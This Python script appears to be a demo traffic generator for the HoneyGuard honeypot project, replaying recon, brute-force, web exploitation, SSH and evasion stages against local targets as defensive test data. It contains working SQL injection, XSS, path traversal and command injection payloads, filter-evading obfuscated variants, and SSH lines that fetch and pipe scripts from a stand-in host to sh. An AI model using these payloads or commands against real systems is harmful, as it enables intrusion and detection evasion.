"""Demo traffic generator that replays a five-stage attack against the running HoneyGuard honeypots."""

import argparse
import logging
import socket
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

try:
    import paramiko
except ImportError:
    paramiko = None

HTTP_TIMEOUT = 5
SSH_CONNECT_TIMEOUT = 5
SSH_PROMPT_TIMEOUT = 5
SHELL_PROMPT_SUFFIX = "# "
TOTAL_STAGES = 5

BROWSER_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
GOBUSTER_UA = "gobuster/3.6"
HYDRA_UA = "Mozilla/5.0 (Hydra)"
SQLMAP_UA = "sqlmap/1.7.2#stable (https://sqlmap.org)"

PROBE_PATHS = ["/.env", "/.git/config", "/wp-admin", "/phpmyadmin", "/backup.sql", "/config.php"]

BRUTE_FORCE_CREDENTIALS = [
    ("admin", "admin"),
    ("admin", "123456"),
    ("root", "toor"),
    ("administrator", "password"),
    ("admin", "P@ssw0rd"),
    ("j.doe", "Winter2026!"),
]

# (label, method, path, params, user_agent)
WEB_EXPLOITS = [
    ("SQL Injection", "GET", "/search", {"q": "' OR 1=1--"}, SQLMAP_UA),
    ("SQL Injection", "GET", "/search", {"q": "x' UNION SELECT username,password FROM users--"}, SQLMAP_UA),
    ("SQL Injection", "POST", "/login", {"username": "admin' OR 1=1--", "password": "x"}, SQLMAP_UA),
    ("XSS", "GET", "/search", {"q": "<script>alert(1)</script>"}, BROWSER_UA),
    ("Path Traversal", "GET", "/download", {"file": "../../etc/passwd"}, BROWSER_UA),
    ("Path Traversal", "GET", "/search", {"q": "../../../etc/passwd"}, BROWSER_UA),
    ("Command Injection", "GET", "/search", {"q": "report;id"}, BROWSER_UA),
    ("Command Injection", "GET", "/search", {"q": "report;cat /etc/passwd"}, BROWSER_UA),
]

SSH_CREDENTIALS = ("root", "toor")
SSH_COMMANDS = [
    "whoami",
    "id",
    "uname -a",
    "ls -la",
    "cat /etc/passwd",
    "wget http://malicious.test/dropper.sh",
    "curl http://malicious.test/payload.sh | sh",
]

# Obfuscated payloads that evade the signature rules and are caught by the ML detector instead.
EVASION_WEB_PAYLOADS = [
    ("Inline-comment SQLi", "GET", "/search", {"q": "1 UN/**/ION SE/**/LECT password FROM users"}, BROWSER_UA),
    ("Double-encoded XSS", "GET", "/view",
     {"doc": "%3Cimg%20src%3Dx%20onpointerdown%3Deval(atob('ZmV0Y2goMSk='))%3E"}, BROWSER_UA),
]
EVASION_SSH_COMMANDS = [
    "python3 -c 'import os;os.system(\"id\")'",
]


class ServiceUnavailable(Exception):
    pass


class Stats:
    def __init__(self):
        self.http_sent = 0
        self.http_failed = 0
        self.ssh_commands = 0
        self.ssh_logins = 0


def stage_header(number, title):
    print(f"\n[Stage {number}/{TOTAL_STAGES}] {title}", flush=True)
    print("-" * 64, flush=True)


def step(message):
    print(f"  -> {message}", flush=True)


def fail_hint(service, target, reason):
    sys.stdout.flush()
    print(f"\n[!] {service} honeypot is unreachable at {target} ({reason}).", file=sys.stderr)
    print("[!] Start the platform first with:  python main.py", file=sys.stderr)


def is_port_open(host, port):
    try:
        with socket.create_connection((host, port), timeout=2):
            return True
    except OSError:
        return False


class HttpAttacker:
    def __init__(self, base_url, delay, stats, source_ip=None):
        self.base_url = base_url.rstrip("/")
        self.delay = delay
        self.stats = stats
        self.source_ip = source_ip

    def send(self, method, path, params=None, user_agent=BROWSER_UA):
        url = self.base_url + path
        data = None
        encoded = urllib.parse.urlencode(params or {})
        if method == "GET" and encoded:
            url = f"{url}?{encoded}"
        elif method == "POST":
            data = encoded.encode("utf-8")

        headers = {"User-Agent": user_agent}
        if data is not None:
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        if self.source_ip:
            headers["X-Forwarded-For"] = self.source_ip

        request = urllib.request.Request(url, data=data, headers=headers, method=method)
        try:
            with urllib.request.urlopen(request, timeout=HTTP_TIMEOUT) as response:
                status = response.status
        except urllib.error.HTTPError as exc:
            # 403/404 pages are expected honeypot responses; the request was still captured.
            status = exc.code
        except (urllib.error.URLError, ConnectionError, socket.timeout, TimeoutError) as exc:
            reason = getattr(exc, "reason", exc)
            raise ServiceUnavailable(f"{method} {path}: {reason}") from None
        finally:
            time.sleep(self.delay)

        self.stats.http_sent += 1
        return status


def stage_recon(http):
    stage_header(1, "HTTP Recon & Directory Probing Burst")
    for path in PROBE_PATHS:
        status = http.send("GET", path, user_agent=GOBUSTER_UA)
        step(f"GET  {path:<22} -> HTTP {status}")


def stage_brute_force(http):
    stage_header(2, "HTTP Credential Brute-Force")
    for username, password in BRUTE_FORCE_CREDENTIALS:
        status = http.send("POST", "/login", {"username": username, "password": password}, HYDRA_UA)
        credential = f"{username}:{password}"
        step(f"POST /login  {credential:<28} -> HTTP {status}")


def send_web_payloads(http, payloads):
    for label, method, path, params, user_agent in payloads:
        status = http.send(method, path, params, user_agent)
        payload = " ".join(f"{key}={value}" for key, value in params.items())
        step(f"{label:<18} {method:<4} {path:<10} {payload[:46]:<46} -> HTTP {status}")


def stage_web_exploitation(http):
    stage_header(3, "HTTP Web Exploitation")
    send_web_payloads(http, WEB_EXPLOITS)


def read_until_prompt(channel, timeout=SSH_PROMPT_TIMEOUT):
    buffer = ""
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if channel.recv_ready():
            chunk = channel.recv(4096)
            if not chunk:
                break
            buffer += chunk.decode("utf-8", errors="replace")
            if buffer.endswith(SHELL_PROMPT_SUFFIX):
                break
        elif channel.closed or channel.exit_status_ready():
            break
        else:
            time.sleep(0.05)
    return buffer


def first_output_line(raw, command):
    lines = [line.strip() for line in raw.replace("\r", "").split("\n")]
    lines = [line for line in lines if line and line != command and not line.endswith("#")]
    return lines[0][:60] if lines else "(no output)"


def stage_ssh(host, port, delay, stats):
    stage_header(4, "SSH Login & Post-Exploitation Commands")
    run_ssh_session(host, port, delay, stats, SSH_COMMANDS)


def stage_evasion(http, host, port, delay, stats):
    stage_header(5, "Obfuscated / Evasion Payloads (ML Anomaly)")
    send_web_payloads(http, EVASION_WEB_PAYLOADS)
    run_ssh_session(host, port, delay, stats, EVASION_SSH_COMMANDS)


def run_ssh_session(host, port, delay, stats, commands):
    username, password = SSH_CREDENTIALS

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(
            host, port=port, username=username, password=password,
            timeout=SSH_CONNECT_TIMEOUT, banner_timeout=10, auth_timeout=10,
            look_for_keys=False, allow_agent=False,
        )
    except (paramiko.SSHException, OSError) as exc:
        client.close()
        raise ServiceUnavailable(f"SSH login: {exc}") from None

    stats.ssh_logins += 1
    step(f"Logged in as {username}:{password} on {host}:{port}")
    try:
        channel = client.invoke_shell(term="xterm", width=200, height=50)
        read_until_prompt(channel)
        for command in commands:
            channel.send(command + "\n")
            output = read_until_prompt(channel)
            stats.ssh_commands += 1
            step(f"$ {command:<44} | {first_output_line(output, command)}")
            time.sleep(delay)
        channel.send("exit\n")
        time.sleep(0.2)
    except (paramiko.SSHException, OSError, EOFError) as exc:
        raise ServiceUnavailable(f"SSH session dropped: {exc}") from None
    finally:
        client.close()


def parse_args():
    parser = argparse.ArgumentParser(
        description="Generate realistic attack traffic against the HoneyGuard honeypots.")
    parser.add_argument("--http-url", default="http://127.0.0.1:8080",
                        help="base URL of the web honeypot (default: %(default)s)")
    parser.add_argument("--ssh-host", default="127.0.0.1",
                        help="SSH honeypot host (default: %(default)s)")
    parser.add_argument("--ssh-port", type=int, default=2222,
                        help="SSH honeypot port (default: %(default)s)")
    parser.add_argument("--delay", type=float, default=0.25,
                        help="seconds to wait between requests (default: %(default)s)")
    parser.add_argument("--source-ip", default=None,
                        help="optional spoofed attacker IP sent via X-Forwarded-For (HTTP only)")
    args = parser.parse_args()
    if args.delay < 0:
        parser.error("--delay must be >= 0")
    return args


def preflight(args):
    parsed = urllib.parse.urlparse(args.http_url)
    http_host = parsed.hostname or "127.0.0.1"
    http_port = parsed.port or (443 if parsed.scheme == "https" else 80)

    ok = True
    if not is_port_open(http_host, http_port):
        fail_hint("Web", args.http_url, "connection refused")
        ok = False
    if not is_port_open(args.ssh_host, args.ssh_port):
        fail_hint("SSH", f"{args.ssh_host}:{args.ssh_port}", "connection refused")
        ok = False
    return ok


def print_summary(stats, started):
    elapsed = time.monotonic() - started
    print("\n" + "=" * 64)
    print("  Attack simulation summary")
    print("=" * 64)
    print(f"  HTTP requests sent : {stats.http_sent}")
    print(f"  SSH logins         : {stats.ssh_logins}")
    print(f"  SSH commands sent  : {stats.ssh_commands}")
    print(f"  Duration           : {elapsed:.1f}s")
    print("-" * 64)
    print("  Refresh the SOC dashboard to see events, alerts and incidents:")
    print("  http://localhost:8501")
    print("  Tip: run 'python main.py --reset-db' first for a clean demo,")
    print("  because only one open incident is kept per source IP.")
    print("=" * 64)


def main():
    args = parse_args()
    if paramiko is None:
        print("[!] paramiko is not installed. Activate the project .venv and retry.", file=sys.stderr)
        return 1
    logging.getLogger("paramiko").setLevel(logging.CRITICAL)

    print("=" * 64)
    print("  HoneyGuard Attack Simulator")
    print(f"  Web target : {args.http_url}")
    print(f"  SSH target : {args.ssh_host}:{args.ssh_port}")
    if args.source_ip:
        print(f"  Spoofed IP : {args.source_ip} (X-Forwarded-For)")
    print("=" * 64)

    if not preflight(args):
        return 1

    stats = Stats()
    started = time.monotonic()
    http = HttpAttacker(args.http_url, args.delay, stats, args.source_ip)
    try:
        stage_recon(http)
        stage_brute_force(http)
        stage_web_exploitation(http)
        stage_ssh(args.ssh_host, args.ssh_port, args.delay, stats)
        stage_evasion(http, args.ssh_host, args.ssh_port, args.delay, stats)
    except ServiceUnavailable as exc:
        print(f"\n[!] Lost connection to a honeypot service: {exc}", file=sys.stderr)
        print("[!] Make sure 'python main.py' is still running, then retry.", file=sys.stderr)
        print_summary(stats, started)
        return 1
    except KeyboardInterrupt:
        print("\n[!] Simulation interrupted by user.")
        print_summary(stats, started)
        return 130

    print_summary(stats, started)
    return 0


if __name__ == "__main__":
    sys.exit(main())
